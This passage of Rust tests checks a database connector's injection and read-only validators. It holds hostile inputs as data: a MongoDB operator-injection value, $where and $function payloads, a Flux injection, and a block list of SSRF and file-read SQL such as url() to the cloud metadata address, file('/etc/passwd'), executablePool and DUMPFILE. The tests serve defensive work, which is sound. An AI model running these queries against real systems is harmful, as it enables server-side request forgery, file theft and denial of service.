        for flavor in ["mysql", "mariadb", "tidb", "oceanbase"] {
            assert!(
                !is_mysql_wire_tx_optional(flavor),
                "expected {flavor} tx enforced"
            );
        }

        // DEF-DATA-17: MongoDB SSL + authSource + safe filter validation
        let mongo_req = DbConnectParams {
            kind: DbKind::Mongodb,
            host: "127.0.0.1".to_owned(),
            port: 27017,
            username: "app".to_owned(),
            password: "pw".to_owned(),
            database: "analytics".to_owned(),
            schema: "app_auth_db".to_owned(),
            charset: String::new(),
            ssl: true,
            trust_server_certificate: true,
            server_version: String::new(),
            deployment: String::new(),
            influx_version: String::new(),
            org: String::new(),
            token: String::new(),
            sqlite_bytes: Vec::new(),
        };
        let mongo_opts = build_mongo_options_with_host(&mongo_req, "127.0.0.1");
        assert!(mongo_opts.tls.is_some());
        assert_eq!(
            mongo_opts
                .credential
                .as_ref()
                .and_then(|c| c.source.as_deref()),
            Some("app_auth_db")
        );

        let params = HashMap::from([
            ("region".to_owned(), "华南".to_owned()),
            ("evil".to_owned(), r#"x","role":{"$ne":"user"#.to_owned()),
        ]);
        let filter_ok = super::parse_safe_mongo_filter(
            r#"{"region":"{:region}","fallback":"{missing:华东}","score":{"$gt":10}}"#,
            &params,
        )
        .expect("valid mongo filter");
        assert_eq!(filter_ok.get_str("region").ok(), Some("华南"));
        assert_eq!(filter_ok.get_str("fallback").ok(), Some("华东"));
        // Parameter containing quotes/braces/$ne must stay a literal string value (zero AST injection)
        let filter_injected = super::parse_safe_mongo_filter(r#"{"region":"{:evil}"}"#, &params)
            .expect("evil param must not break JSON or inject keys");
        assert_eq!(filter_injected.len(), 1);
        assert_eq!(
            filter_injected.get_str("region").ok(),
            Some(r#"x","role":{"$ne":"user"#)
        );
        assert!(!filter_injected.contains_key("role"));
        assert!(super::parse_safe_mongo_filter(r#"{"$where":"sleep(1000)"}"#, &params).is_err());
        assert!(
            super::parse_safe_mongo_filter(r#"{"x":{"$function":{"body":"x"}}}"#, &params).is_err()
        );

        // PG binary NUMERIC where all wire bytes are valid ASCII UTF-8 (e.g. 100.01: 0x00,0x64)
        let mut pg_ascii_bytes = Vec::new();
        pg_ascii_bytes.extend_from_slice(&2u16.to_be_bytes());
        pg_ascii_bytes.extend_from_slice(&0i16.to_be_bytes());
        pg_ascii_bytes.extend_from_slice(&0u16.to_be_bytes());
        pg_ascii_bytes.extend_from_slice(&2u16.to_be_bytes());
        pg_ascii_bytes.extend_from_slice(&100u16.to_be_bytes());
        pg_ascii_bytes.extend_from_slice(&100u16.to_be_bytes());
        assert!(
            std::str::from_utf8(&pg_ascii_bytes).is_ok(),
            "test fixture verifies binary bytes are also valid UTF-8"
        );
        assert_eq!(
            super::decode_pg_numeric_bytes(&pg_ascii_bytes).as_deref(),
            Some("100.01")
        );
        // PG binary NUMERIC negative small decimal -0.00001234 (weight=-2, sign=0x4000, dscale=8)
        let mut pg_small_neg = Vec::new();
        pg_small_neg.extend_from_slice(&1u16.to_be_bytes());
        pg_small_neg.extend_from_slice(&(-2i16).to_be_bytes());
        pg_small_neg.extend_from_slice(&0x4000u16.to_be_bytes());
        pg_small_neg.extend_from_slice(&8u16.to_be_bytes());
        pg_small_neg.extend_from_slice(&1234u16.to_be_bytes());
        assert_eq!(
            super::decode_pg_numeric_bytes(&pg_small_neg).as_deref(),
            Some("-0.00001234")
        );

        // DEF-DATA-17: InfluxDB rangeStart sanitizer prevents Flux injection & rejects bogus dates
        assert_eq!(super::sanitize_influx_range_start("-7d"), "-7d");
        assert_eq!(super::sanitize_influx_range_start("-24h"), "-24h");
        assert_eq!(
            super::sanitize_influx_range_start("2026-01-01T00:00:00Z"),
            "2026-01-01T00:00:00Z"
        );
        assert_eq!(super::sanitize_influx_range_start("---T------"), "-30d");
        assert_eq!(
            super::sanitize_influx_range_start("-1d) |> http.post(...)"),
            "-30d"
        );

        // DEF-DATA-05: HttpSql strict readonly validator blocks SSRF table functions & keywords
        for blocked in [
            "SELECT * FROM url('http://169.254.169.254/latest/meta-data/')",
            "SELECT * FROM s3('https://bucket/key')",
            "SELECT * FROM file('/etc/passwd')",
            "SELECT * FROM remote('10.0.0.1:9000', db, tbl)",
            "SELECT * FROM remote_secure('10.0.0.1:9440', db, tbl)",
            "SELECT * FROM remoteSecure('10.0.0.1:9440', db, tbl)",
            "SELECT * FROM cluster('default', db, tbl)",
            "SELECT * FROM clusterAllReplicas('default', db, tbl)",
            "SELECT * FROM executablePool('cat /etc/passwd', 'TabSeparated', 'a String')",
            "SELECT * FROM gcs('https://storage.googleapis.com/b/o')",
            "SELECT * FROM hdfs('hdfs://nn/file')",
            "SELECT * FROM jdbc('pg', 'SELECT 1')",
            "SELECT * FROM mysql('10.0.0.1:3306', 'db', 't', 'u', 'p')",
            "SELECT * FROM postgresql('10.0.0.1:5432', 'db', 't', 'u', 'p')",
            "SELECT sleep(5)",
            "SELECT benchmark(1000000, md5('a'))",
            "SELECT pg_sleep(5)",
            "SYSTEM RELOAD DICTIONARY",
            "EXPLAIN SELECT 1",
            "PRAGMA table_info(x)",
            "VACUUM",
            "SELECT 1 INTO DUMPFILE '/tmp/x'",
            "PREPARE stmt FROM 'SELECT 1'",
            "DEALLOCATE PREPARE stmt",
            "WAITFOR DELAY '0:0:5'",
            "HANDLER tbl OPEN",
        ] {
            assert!(
                validate_readonly_sql(blocked, SqlDialect::HttpSql).is_err(),
                "expected HttpSql rejection for `{blocked}`"
            );
        }
        // Benign column names matching table function names are still allowed without `(`
        assert!(
            validate_readonly_sql(
                "SELECT url, file, s3, remote FROM access_logs LIMIT 10",
                SqlDialect::HttpSql
            )
            .is_ok()
        );
    }

    #[tokio::test]
    async fn def_data_21_live_mysql_decimal_query_returns_exact_numbers() {
        let cfg = DataDbConfig::parse("127.0.0.1:3307", false);
        let conn = DbConnectParams {
            kind: DbKind::Mysql,
            host: "127.0.0.1".to_owned(),
            port: 3307,
            username: "digitaltwin".to_owned(),
            password: "digitaltwin-local".to_owned(),
            database: "digitaltwin".to_owned(),
            schema: String::new(),
            charset: "utf8mb4".to_owned(),
            ssl: false,
            trust_server_certificate: false,
            server_version: String::new(),
            deployment: String::new(),
            influx_version: String::new(),
            org: String::new(),
            token: String::new(),
            sqlite_bytes: Vec::new(),
        };
        let (tables, _warnings, _elapsed) = execute_db_query(
            &cfg,
            DbQueryParams {
                conn,
                mode: DbQueryMode::Sql,
                selected_tables: Vec::new(),
                sql: "SELECT CAST(120.50 AS DECIMAL(10,2)) AS amount, CAST(290.75 AS DECIMAL(10,2)) AS tax, CAST(180.00 AS DECIMAL(10,2)) AS discount, CAST(-42.125 AS DECIMAL(12,3)) AS neg".to_owned(),
                params: HashMap::new(),
                max_rows: 10,
            },
        )
        .await
        .expect("live MySQL 5.6 DECIMAL query must succeed");
        assert_eq!(tables.len(), 1);
        let row = &tables[0].rows[0];
        assert_eq!(
            row["amount"],
            json!(120.5),
            "DECIMAL(10,2) must decode to 120.5, not null"
        );
        assert_eq!(
            row["tax"],
            json!(290.75),
            "DECIMAL(10,2) must decode to 290.75, not null"
        );
        assert_eq!(
            row["discount"],
            json!(180.0),
            "DECIMAL(10,2) 180.00 must decode to 180.0, not null"
        );
        assert_eq!(
            row["neg"],
            json!(-42.125),
            "negative DECIMAL must decode accurately"
        );
    }
}
